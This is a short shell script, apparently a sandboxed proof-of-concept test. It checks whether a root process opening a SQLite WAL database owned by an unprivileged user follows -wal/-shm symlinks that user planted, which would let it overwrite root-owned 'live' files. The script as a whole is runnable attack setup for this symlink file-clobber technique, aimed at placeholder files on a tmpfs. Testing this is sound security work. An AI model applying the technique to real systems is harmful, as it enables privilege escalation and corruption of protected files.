#!/bin/sh
# inside unshare -m: does root (live) opening a staging-owned WAL SQLite DB follow planted -wal/-shm/-journal symlinks?
mount -t tmpfs -o mode=755 tmpfs /mnt
mkdir -p /mnt/live /mnt/stg/db; chown -R nobody /mnt/stg
printf 'LIVE-CONFIG\n' > /mnt/live/victim-shm; printf 'LIVE-CONFIG\n' > /mnt/live/victim-wal; printf 'LIVE-CONFIG\n' > /mnt/live/victim-journal
su -s /bin/sh nobody -c "php -r '\$d=new PDO(\"sqlite:/mnt/stg/db/shop.sqlite\"); \$d->exec(\"PRAGMA journal_mode=WAL\"); \$d->exec(\"create table customers(id integer primary key, email text)\"); \$d->exec(\"insert into customers values(1,\\\"a@b\\\")\");'"
ls -la /mnt/stg/db
su -s /bin/sh nobody -c "cd /mnt/stg/db && rm -f shop.sqlite-wal shop.sqlite-shm && ln -s /mnt/live/victim-wal shop.sqlite-wal && ln -s /mnt/live/victim-shm shop.sqlite-shm"
php -r '$d=new PDO("sqlite:/mnt/stg/db/shop.sqlite"); $d->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION); try { echo $d->query("PRAGMA journal_mode")->fetchColumn(), "\n"; $d->exec("update customers set email=\"x\" where id=1"); echo "update ok\n"; } catch (Throwable $e) { echo "ERR ", $e->getMessage(), "\n"; }'
ls -la /mnt/live; for f in /mnt/live/*; do printf '%s: ' $f; head -c 20 $f | od -c | head -1; done
